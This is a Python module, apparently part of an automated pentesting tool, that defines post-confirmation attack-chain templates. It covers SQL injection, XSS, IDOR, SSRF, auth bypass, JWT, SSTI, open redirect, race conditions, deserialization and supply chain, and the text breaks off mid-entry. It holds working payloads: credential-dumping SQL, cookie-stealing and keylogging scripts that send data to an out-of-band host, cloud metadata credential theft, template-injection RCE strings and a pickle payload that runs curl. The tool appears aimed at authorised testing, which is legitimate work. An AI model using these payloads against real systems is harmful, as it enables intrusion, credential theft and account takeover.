"""Escalation Templates — deterministic post-confirmation attack chains.

When a hypothesis worker confirms a vulnerability signal, the Run Controller
uses these templates to generate PRIORITY escalation hypotheses that prove
real-world impact. These are proven pentester chains — no LLM needed.

Each vuln type maps to 3-9 escalation hypotheses with concrete payloads,
path templates, and success indicators. Templates use {base_url}, {endpoint},
and {oob_url} placeholders filled at dispatch time.

Feature flag: ESCALATION_SPAWNING_ENABLED (default false).
"""
import logging
import os
from typing import Any, Dict, List, Optional
from urllib.parse import urlparse

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Feature flag
# ---------------------------------------------------------------------------
ESCALATION_SPAWNING_ENABLED = os.getenv(
    "ESCALATION_SPAWNING_ENABLED", "false"
).lower() in ("true", "1", "yes")

# ---------------------------------------------------------------------------
# Escalation type constants
# ---------------------------------------------------------------------------
ESCALATION_DATA_EXFIL = "data_exfiltration"
ESCALATION_PRIV_ESC = "privilege_escalation"
ESCALATION_LATERAL = "lateral_movement"
ESCALATION_PERSISTENCE = "persistence"
ESCALATION_IMPACT_PROOF = "impact_proof"
ESCALATION_BLIND_CONFIRM = "blind_confirmation"
ESCALATION_CHAIN = "attack_chain"

# ---------------------------------------------------------------------------
# SQL Injection escalations
# ---------------------------------------------------------------------------
_SQLI_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "SQLi — Extract DB version via UNION",
        "description": (
            "Confirm exploitability by extracting the database version string. "
            "Adjusts column count to match the original query via ORDER BY probing."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "' UNION SELECT NULL,version(),NULL-- -",
        "success_indicators": [
            "PostgreSQL", "MySQL", "MariaDB", "Microsoft SQL Server",
            "Oracle Database", "SQLite",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "SQLi — Enumerate databases via information_schema",
        "description": (
            "List all database names accessible to the current DB user. "
            "Proves access scope beyond the application database."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "' UNION SELECT NULL,schema_name,NULL "
            "FROM information_schema.schemata-- -"
        ),
        "success_indicators": [
            "information_schema", "mysql", "performance_schema",
            "pg_catalog", "public",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "SQLi — Enumerate tables in current database",
        "description": (
            "Extract table names from information_schema.tables to map the "
            "data model and identify high-value targets (users, payments, etc.)."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "' UNION SELECT NULL,table_name,NULL "
            "FROM information_schema.tables "
            "WHERE table_schema=database()-- -"
        ),
        "success_indicators": [
            "users", "accounts", "credentials", "payments", "orders",
            "sessions", "tokens",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "SQLi — Extract user credentials",
        "description": (
            "Attempt to dump username and password/hash columns from the "
            "most likely credentials table. Critical impact proof."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "' UNION SELECT NULL,CONCAT(username,0x3a,password),NULL "
            "FROM users LIMIT 10-- -"
        ),
        "success_indicators": [
            "admin:", "$2b$", "$2a$", "$2y$", "pbkdf2", "scrypt",
            "sha256:", "md5:", "bcrypt",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "SQLi — Blind time-based confirmation",
        "description": (
            "Inject SLEEP/pg_sleep/WAITFOR DELAY to confirm blind injection "
            "via measurable response time delta (>4s difference)."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "' AND SLEEP(5)-- -",
        "success_indicators": ["response_time_gt_4s"],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_BLIND_CONFIRM,
    },
    {
        "title": "SQLi — Blind boolean-based differential",
        "description": (
            "Compare responses between AND 1=1 (true) and AND 1=2 (false) "
            "to confirm blind boolean injection via content difference."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "' AND 1=1-- -|' AND 1=2-- -",
        "success_indicators": ["response_diff_detected"],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_BLIND_CONFIRM,
    },
    {
        "title": "SQLi — File read via LOAD_FILE",
        "description": (
            "Attempt to read /etc/passwd via MySQL LOAD_FILE() to prove "
            "file-system read access from the database context."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "' UNION SELECT NULL,LOAD_FILE('/etc/passwd'),NULL-- -",
        "success_indicators": ["root:x:0:0", "/bin/bash", "/bin/sh", "nologin"],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "SQLi — Error-based extraction (extractvalue/updatexml)",
        "description": (
            "Use XML functions to force database errors that leak data in "
            "the error message. Works on MySQL 5.1+ and MariaDB."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "' AND extractvalue(1,CONCAT(0x7e,(SELECT version()),0x7e))-- -"
        ),
        "success_indicators": [
            "XPATH syntax error", "~5.", "~8.", "~10.", "~Maria",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "SQLi — OOB exfiltration via DNS (LOAD_FILE to OOB)",
        "description": (
            "Trigger an out-of-band DNS lookup by loading a UNC path or "
            "crafted URL containing query results. Confirms blind SQLi "
            "when in-band and time-based channels are filtered."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "' UNION SELECT NULL,"
            "LOAD_FILE(CONCAT('\\\\\\\\',version(),'.{oob_url}\\\\share')),NULL-- -"
        ),
        "success_indicators": ["oob_dns_callback_received"],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_BLIND_CONFIRM,
    },
]

# ---------------------------------------------------------------------------
# XSS escalations
# ---------------------------------------------------------------------------
_XSS_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "XSS — Cookie theft via OOB exfiltration",
        "description": (
            "Inject a script that exfiltrates document.cookie to an "
            "out-of-band callback URL. Proves session hijack feasibility."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "<script>new Image().src='https://{oob_url}/?c='+document.cookie</script>"
        ),
        "success_indicators": ["oob_http_callback_received", "cookie_value_in_oob"],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "XSS — Stored persistence check",
        "description": (
            "Submit the XSS payload, then reload the page in a fresh "
            "browser context to confirm the payload persists (stored XSS)."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": (
            "<img src=x onerror=\"fetch('https://{oob_url}/?stored=1')\">"
        ),
        "success_indicators": [
            "oob_http_callback_received", "payload_present_on_reload",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_PERSISTENCE,
    },
    {
        "title": "XSS — DOM-based via fragment/referrer",
        "description": (
            "Test DOM XSS sinks by injecting payloads via location.hash "
            "and document.referrer. No server round-trip needed."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}#<img src=x onerror=alert(1)>",
        "payload": "#<img src=x onerror=fetch('https://{oob_url}/?dom=1')>",
        "success_indicators": [
            "oob_http_callback_received", "payload_reflected_in_dom",
        ],
        "severity_if_confirmed": "medium",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "XSS — CSP bypass via meta tag / nonce reuse",
        "description": (
            "Attempt CSP bypass by injecting a <meta> tag to override the "
            "policy, or reusing a nonce value observed in the page source."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "<meta http-equiv='Content-Security-Policy' "
            "content=\"script-src 'unsafe-inline'\">"
            "<script>fetch('https://{oob_url}/?csp=bypassed')</script>"
        ),
        "success_indicators": ["oob_http_callback_received", "csp_bypass_confirmed"],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_CHAIN,
    },
    {
        "title": "XSS — Keylogger injection",
        "description": (
            "Inject a keypress event listener that exfiltrates keystrokes "
            "to an OOB endpoint. Proves credential-capture capability."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": (
            "<script>document.addEventListener('keypress',function(e){"
            "new Image().src='https://{oob_url}/?k='+e.key})</script>"
        ),
        "success_indicators": ["oob_http_callback_received", "keystrokes_captured"],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "XSS — Session hijack chain",
        "description": (
            "Full chain: steal session token via XSS, replay it in a "
            "separate browser context, and confirm access to the victim "
            "account. Proves complete account takeover."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "<script>fetch('https://{oob_url}/steal',{method:'POST',"
            "body:document.cookie})</script>"
        ),
        "success_indicators": [
            "session_token_received", "session_replay_successful",
            "victim_account_accessed",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_CHAIN,
    },
]

# ---------------------------------------------------------------------------
# IDOR escalations
# ---------------------------------------------------------------------------
_IDOR_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "IDOR — Horizontal ID enumeration",
        "description": (
            "Iterate sequential IDs (1, 2, 3, ...) on the vulnerable endpoint "
            "to enumerate accessible resources. Counts how many respond 200."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "id=1|id=2|id=3|id=100|id=101|id=999",
        "success_indicators": [
            "multiple_200_responses", "different_user_data_in_response",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "IDOR — Vertical escalation to admin (ID 0 or 1)",
        "description": (
            "Access the resource with ID 0 or 1 which typically belongs to "
            "the first/admin user. Compare response fields against own user."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "id=0|id=1",
        "success_indicators": [
            "admin", "role\":\"admin", "is_admin\":true",
            "superuser", "different_user_data",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_PRIV_ESC,
    },
    {
        "title": "IDOR — UUID sequential pattern detection",
        "description": (
            "Analyze observed UUIDs for sequential or predictable patterns "
            "(v1 timestamp-based, short IDs, incrementing suffixes). "
            "Attempt to predict and access adjacent resources."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "uuid_prediction_mode",
        "success_indicators": [
            "sequential_uuid_confirmed", "predicted_resource_accessible",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "IDOR — HTTP method override (GET to PUT/DELETE)",
        "description": (
            "If GET exposes another user's data, try PUT/PATCH/DELETE on the "
            "same endpoint to prove write/delete access. Escalates read to write."
        ),
        "http_method": "PUT",
        "path_template": "{endpoint}",
        "payload": "{\"name\": \"idor_write_test\"}",
        "success_indicators": [
            "200_on_put", "resource_modified", "204_on_delete",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_PRIV_ESC,
    },
    {
        "title": "IDOR — Response comparison (own user vs other user)",
        "description": (
            "Fetch the resource as the authenticated user, then fetch with "
            "another user's ID. Diff responses to prove data leakage of "
            "PII, emails, addresses, or financial data."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "compare_own_vs_other",
        "success_indicators": [
            "email_mismatch", "pii_in_other_response", "address_leak",
            "phone_leak", "financial_data_leak",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
]

# ---------------------------------------------------------------------------
# SSRF escalations
# ---------------------------------------------------------------------------
_SSRF_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "SSRF — AWS IMDSv1 metadata credential theft",
        "description": (
            "Fetch the AWS instance metadata service at "
            "169.254.169.254/latest/meta-data/iam/security-credentials/ "
            "to extract temporary IAM credentials. Critical cloud impact."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "success_indicators": [
            "AccessKeyId", "SecretAccessKey", "Token",
            "arn:aws:iam", "AKIA", "ASIA",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "SSRF — GCP metadata token theft",
        "description": (
            "Fetch the GCP metadata endpoint to extract service account "
            "tokens. Requires Metadata-Flavor: Google header."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "http://metadata.google.internal/computeMetadata/v1/"
            "instance/service-accounts/default/token"
        ),
        "success_indicators": [
            "access_token", "token_type", "expires_in",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "SSRF — Internal port scan",
        "description": (
            "Probe common internal service ports on 127.0.0.1 to map the "
            "internal network topology from the server's perspective."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "http://127.0.0.1:22|http://127.0.0.1:80|http://127.0.0.1:443|"
            "http://127.0.0.1:3306|http://127.0.0.1:5432|http://127.0.0.1:6379|"
            "http://127.0.0.1:8080|http://127.0.0.1:9200"
        ),
        "success_indicators": [
            "SSH-2.0", "redis_version", "elasticsearch",
            "response_size_differs", "connection_refused_vs_timeout",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_LATERAL,
    },
    {
        "title": "SSRF — Internal service interaction (Redis/Elasticsearch)",
        "description": (
            "Attempt to interact with internal services: Redis SLAVEOF/INFO, "
            "Elasticsearch _cat/indices. Proves lateral movement capability."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "http://127.0.0.1:6379/INFO|"
            "http://127.0.0.1:9200/_cat/indices"
        ),
        "success_indicators": [
            "redis_version", "connected_clients", "health status",
            "green", "yellow", "index",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_LATERAL,
    },
    {
        "title": "SSRF — DNS rebinding setup",
        "description": (
            "Use a DNS rebinding service (e.g. rbndr.us) to bypass "
            "allowlist checks that resolve the hostname before fetching. "
            "First resolution returns external IP, second returns 127.0.0.1."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "http://7f000001.c0a80001.rbndr.us/",
        "success_indicators": [
            "internal_content_returned", "different_response_than_external",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_CHAIN,
    },
    {
        "title": "SSRF — OOB confirmation via external callback",
        "description": (
            "Force the server to make an HTTP request to an OOB endpoint "
            "to definitively confirm SSRF when responses are not reflected."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "https://{oob_url}/ssrf-confirm",
        "success_indicators": ["oob_http_callback_received"],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_BLIND_CONFIRM,
    },
]

# ---------------------------------------------------------------------------
# Auth bypass escalations
# ---------------------------------------------------------------------------
_AUTH_BYPASS_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "Auth Bypass — Access admin panel",
        "description": (
            "Attempt to access common admin endpoints without authentication "
            "or with the bypassed auth state. Proves privilege escalation."
        ),
        "http_method": "GET",
        "path_template": "{base_url}/admin",
        "payload": (
            "/admin|/dashboard|/api/admin/users|"
            "/api/v1/admin/users|/admin/settings"
        ),
        "success_indicators": [
            "admin_panel_content", "user_list", "200_with_admin_data",
            "settings", "configuration",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_PRIV_ESC,
    },
    {
        "title": "Auth Bypass — Privilege escalation via role parameter",
        "description": (
            "Modify the role/is_admin/privilege parameter in the user "
            "profile update request to escalate to admin."
        ),
        "http_method": "PUT",
        "path_template": "{base_url}/api/v1/users/me",
        "payload": "{\"role\": \"admin\", \"is_admin\": true}",
        "success_indicators": [
            "role_changed", "admin_access_granted", "200_with_elevated_role",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_PRIV_ESC,
    },
    {
        "title": "Auth Bypass — Password reset for other user",
        "description": (
            "Trigger a password reset for a different user account by "
            "manipulating the user ID, email, or token in the reset flow."
        ),
        "http_method": "POST",
        "path_template": "{base_url}/api/v1/auth/reset-password",
        "payload": "{\"email\": \"admin@target.com\", \"user_id\": \"1\"}",
        "success_indicators": [
            "reset_email_sent", "200_ok", "token_generated",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_CHAIN,
    },
    {
        "title": "Auth Bypass — OAuth redirect_uri token theft",
        "description": (
            "If OAuth is in use, manipulate redirect_uri to point to an "
            "attacker-controlled endpoint. Captures the authorization code "
            "or access token."
        ),
        "http_method": "GET",
        "path_template": "{base_url}/oauth/authorize",
        "payload": "redirect_uri=https://{oob_url}/oauth-callback",
        "success_indicators": [
            "redirect_to_oob", "code_param_in_redirect",
            "token_in_fragment",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
    {
        "title": "Auth Bypass — API key enumeration",
        "description": (
            "Enumerate API keys or tokens by iterating predictable patterns, "
            "checking common default keys, or accessing key management endpoints."
        ),
        "http_method": "GET",
        "path_template": "{base_url}/api/v1/keys",
        "payload": (
            "/api/v1/keys|/api/v1/tokens|/api/v1/api-keys|"
            "/api/v1/users/me/api-key"
        ),
        "success_indicators": [
            "api_key", "secret_key", "token_value", "key_list",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
]

# ---------------------------------------------------------------------------
# JWT escalations
# ---------------------------------------------------------------------------
_JWT_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "JWT — Algorithm none bypass",
        "description": (
            "Modify the JWT header to set alg:none and remove the signature. "
            "If the server accepts it, authentication is fully bypassed."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            '{"alg":"none","typ":"JWT"}.{"sub":"admin","role":"admin"}.empty_sig'
        ),
        "success_indicators": [
            "200_with_admin_context", "admin_data_returned", "no_401",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_PRIV_ESC,
    },
    {
        "title": "JWT — RS256 to HS256 algorithm confusion",
        "description": (
            "Change the algorithm from RS256 to HS256 and sign with the "
            "public key (which is often exposed). The server uses the public "
            "key as HMAC secret, accepting the forged token."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "alg_switch_rs256_to_hs256_sign_with_public_key",
        "success_indicators": [
            "200_accepted", "token_validated", "admin_context_achieved",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_PRIV_ESC,
    },
    {
        "title": "JWT — Expired token reuse",
        "description": (
            "Replay a JWT with an expired 'exp' claim. If the server does "
            "not validate expiration, sessions never truly expire."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "replay_expired_token",
        "success_indicators": [
            "200_with_valid_session", "no_expiration_error",
        ],
        "severity_if_confirmed": "medium",
        "escalation_type": ESCALATION_PERSISTENCE,
    },
    {
        "title": "JWT — JWK header injection",
        "description": (
            "Embed an attacker-controlled JWK in the JWT header. If the "
            "server trusts the embedded key, arbitrary tokens can be forged."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "inject_jwk_in_header_self_signed",
        "success_indicators": [
            "200_accepted", "forged_token_validated",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_PRIV_ESC,
    },
    {
        "title": "JWT — Kid path traversal to known secret",
        "description": (
            "Set the kid (Key ID) header to a path traversal pointing to "
            "a file with known content (e.g. /dev/null for empty string). "
            "Sign the token with that known value."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": '{"kid":"../../../../../../dev/null","alg":"HS256"}',
        "success_indicators": [
            "200_accepted", "token_validated_with_null_key",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_PRIV_ESC,
    },
]

# ---------------------------------------------------------------------------
# SSTI escalations
# ---------------------------------------------------------------------------
_SSTI_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "SSTI — Jinja2 RCE via config globals",
        "description": (
            "Traverse the Jinja2 MRO chain to reach os.popen() and execute "
            "a system command. Proves remote code execution."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": (
            "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}"
        ),
        "success_indicators": ["uid=", "gid=", "groups="],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "SSTI — Twig RCE via registerUndefinedFilterCallback",
        "description": (
            "Exploit Twig's registerUndefinedFilterCallback to register "
            "exec() as a filter callback, then invoke it."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": (
            "{{_self.env.registerUndefinedFilterCallback('exec')}}"
            "{{_self.env.getFilter('id')}}"
        ),
        "success_indicators": ["uid=", "gid=", "groups="],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "SSTI — Freemarker RCE via Execute",
        "description": (
            "Use Freemarker's built-in Execute class to run arbitrary "
            "system commands."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": (
            '${\"freemarker.template.utility.Execute\"?new()(\"id\")}'
        ),
        "success_indicators": ["uid=", "gid=", "groups="],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "SSTI — Generic math confirmation ({{7*7}} = 49)",
        "description": (
            "Inject {{7*7}} and check for 49 in the response. Confirms "
            "template injection without triggering WAF rules on dangerous "
            "keywords. Follow up with engine-specific RCE."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": "{{7*7}}",
        "success_indicators": ["49"],
        "severity_if_confirmed": "medium",
        "escalation_type": ESCALATION_BLIND_CONFIRM,
    },
]

# ---------------------------------------------------------------------------
# Open redirect escalations
# ---------------------------------------------------------------------------
_OPEN_REDIRECT_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "Open Redirect — OAuth token theft chain",
        "description": (
            "Chain the open redirect with an OAuth flow: set redirect_uri "
            "to the vulnerable endpoint which redirects to attacker domain, "
            "capturing the authorization code."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": (
            "?redirect_uri={endpoint}%3Fnext%3Dhttps%3A%2F%2F{oob_url}"
        ),
        "success_indicators": [
            "code_param_in_redirect", "token_captured_at_oob",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_CHAIN,
    },
    {
        "title": "Open Redirect — Phishing chain to attacker domain",
        "description": (
            "Demonstrate that the trusted domain can redirect users to "
            "an arbitrary external URL. Proves phishing viability."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "?next=https://{oob_url}/phishing-page",
        "success_indicators": [
            "302_to_oob", "location_header_contains_oob",
        ],
        "severity_if_confirmed": "medium",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "Open Redirect — SSRF via server-side redirect",
        "description": (
            "If the redirect is followed server-side (not client-side 302), "
            "chain it into SSRF to reach internal services."
        ),
        "http_method": "GET",
        "path_template": "{endpoint}",
        "payload": "?next=http://169.254.169.254/latest/meta-data/",
        "success_indicators": [
            "ami-id", "instance-id", "iam", "security-credentials",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_CHAIN,
    },
]

# ---------------------------------------------------------------------------
# Race condition escalations
# ---------------------------------------------------------------------------
_RACE_CONDITION_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "Race Condition — Concurrent coupon redemption",
        "description": (
            "Send 10 parallel requests to redeem the same single-use coupon. "
            "If more than one succeeds, proves race condition."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": "parallel_requests=10|same_coupon_code",
        "success_indicators": [
            "multiple_success_responses", "balance_changed_multiple_times",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "Race Condition — Double-spend on balance transfer",
        "description": (
            "Send concurrent transfer requests that together exceed the "
            "account balance. If both succeed, funds are created from nothing."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": "parallel_transfers=2|amount=full_balance",
        "success_indicators": [
            "both_transfers_succeeded", "negative_balance",
            "total_transferred_exceeds_original",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "Race Condition — Duplicate account creation",
        "description": (
            "Send concurrent account registration requests with the same "
            "username/email. If both succeed, uniqueness constraint is broken."
        ),
        "http_method": "POST",
        "path_template": "{base_url}/api/v1/auth/register",
        "payload": "parallel_requests=5|same_username",
        "success_indicators": [
            "multiple_201_responses", "duplicate_account_created",
        ],
        "severity_if_confirmed": "medium",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "Race Condition — TOCTOU on file upload + processing",
        "description": (
            "Upload a benign file, then race to replace it with a malicious "
            "one before the server finishes processing/validation."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": "upload_benign_then_race_replace_with_malicious",
        "success_indicators": [
            "malicious_file_processed", "validation_bypassed",
        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_CHAIN,
    },
]

# ---------------------------------------------------------------------------
# Deserialization escalations
# ---------------------------------------------------------------------------
_DESERIALIZATION_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "Deserialization — Java ysoserial CommonsCollections",
        "description": (
            "Generate a ysoserial CommonsCollections1 gadget chain that "
            "executes 'curl {oob_url}'. Base64-encode and submit to the "
            "deserialization endpoint."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": (
            "ysoserial_commons_collections1_base64|"
            "cmd=curl https://{oob_url}/java-deser"
        ),
        "success_indicators": ["oob_http_callback_received"],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "Deserialization — Python pickle RCE",
        "description": (
            "Craft a pickle payload that imports os and executes a command "
            "on deserialization. Common in Flask session cookies and "
            "celery task serialization."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": (
            "cos\nsystem\n(S'curl https://{oob_url}/pickle-rce'\ntR."
        ),
        "success_indicators": ["oob_http_callback_received"],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "Deserialization — PHP unserialize gadget chain",
        "description": (
            "Craft a PHP serialized object targeting __wakeup or __destruct "
            "methods in common frameworks (Laravel, Symfony) to achieve RCE."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": (
            'O:40:"Illuminate\\Broadcasting\\PendingBroadcast":1:'
            '{s:9:"\\x00*\\x00events";O:28:"Illuminate\\Events\\Dispatcher"'
            ':1:{s:12:"\\x00*\\x00listeners";a:1:{s:8:"anything";a:1:'
            '{i:0;s:6:"system";}}}}'
        ),
        "success_indicators": [
            "uid=", "command_output", "oob_http_callback_received",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "Deserialization — .NET ViewState (ObjectStateFormatter)",
        "description": (
            "Generate a ysoserial.net ObjectStateFormatter payload targeting "
            "ASP.NET ViewState. Requires the machineKey or a known validation "
            "key (check web.config disclosure)."
        ),
        "http_method": "POST",
        "path_template": "{endpoint}",
        "payload": (
            "ysoserial_net_object_state_formatter|"
            "cmd=curl https://{oob_url}/dotnet-deser"
        ),
        "success_indicators": ["oob_http_callback_received"],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
]

# ---------------------------------------------------------------------------
# Supply chain escalations
# ---------------------------------------------------------------------------
_SUPPLY_CHAIN_ESCALATIONS: List[Dict[str, Any]] = [
    {
        "title": "Supply Chain — npm package name availability",
        "description": (
            "Check if internal package names referenced in package.json "
            "are available on the public npm registry. If available, "
            "dependency confusion is possible."
        ),
        "http_method": "GET",
        "path_template": "https://registry.npmjs.org/{package_name}",
        "payload": "check_npm_registry_404",
        "success_indicators": ["404_not_found", "package_name_available"],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_CHAIN,
    },
    {
        "title": "Supply Chain — PyPI package name squatting check",
        "description": (
            "Check if internal Python package names are available on PyPI. "
            "Available names can be registered by attackers for dependency "
            "confusion."
        ),
        "http_method": "GET",
        "path_template": "https://pypi.org/pypi/{package_name}/json",
        "payload": "check_pypi_registry_404",
        "success_indicators": ["404_not_found", "package_name_available"],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_CHAIN,
    },
    {
        "title": "Supply Chain — Dependency confusion (internal name on public registry)",
        "description": (
            "Verify that an internal package name exists on a public "
            "registry with a higher version number than the internal one. "
            "Package managers prefer higher versions from public registries."
        ),
        "http_method": "GET",
        "path_template": "{base_url}",
        "payload": "compare_internal_vs_public_version",
        "success_indicators": [
            "public_version_higher", "no_registry_scope_restriction",
        ],
        "severity_if_confirmed": "critical",
        "escalation_type": ESCALATION_CHAIN,
    },
    {
        "title": "Supply Chain — Known CVE in pinned dependency",
        "description": (
            "Cross-reference pinned dependency versions against the NVD/OSV "
            "database. Flag any dependency with a known CVE at the exact "
            "pinned version."
        ),
        "http_method": "GET",
        "path_template": "https://api.osv.dev/v1/query",
        "payload": "query_osv_for_pinned_versions",
        "success_indicators": [
            "cve_id_found", "severity_critical", "severity_high",
            "fix_available",
        ],
        "severity_if_confirmed": "medium",
        "escalation_type": ESCALATION_IMPACT_PROOF,
    },
    {
        "title": "Supply Chain — GitHub Actions secret exfiltration via workflow",
        "description": (
            "Analyze workflow files for patterns that could leak secrets: "
            "pull_request_target with checkout of PR branch, workflow_run "
            "with artifact access, or echo of secret values."
        ),
        "http_method": "GET",
        "path_template": "{base_url}/.github/workflows/",
        "payload": "analyze_workflow_for_secret_exfil",
        "success_indicators": [
            "pull_request_target_with_checkout",
            "secrets_in_echo_or_env",
            "workflow_run_artifact_access",
